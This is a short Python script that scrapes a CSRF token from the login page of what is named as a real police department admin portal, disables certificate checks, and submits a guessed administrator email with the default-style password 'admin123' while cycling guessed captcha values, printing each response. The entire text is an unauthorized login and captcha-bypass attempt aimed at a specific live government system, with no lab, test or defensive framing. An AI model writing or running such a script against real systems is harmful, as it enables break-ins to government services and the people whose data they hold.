import requests, re
requests.packages.urllib3.disable_warnings()
s = requests.Session(); s.verify = False
base = "https://admin.punepolice.gov.in"
r = s.get(base + "/login", timeout=15)
tok = re.search(r'name="_token" value="([^"]+)"', r.text).group(1)
for cap in ["12345", "abcde", "00000"]:
    r2 = s.post(base + "/login", data={"_token":tok,"email":"admin@punepolice.gov.in",
        "password":"admin123","captcha":cap}, timeout=15, allow_redirects=False)
    loc = r2.headers.get("Location","")
    print(f"captcha='{cap}' -> {r2.status_code} loc={loc}")
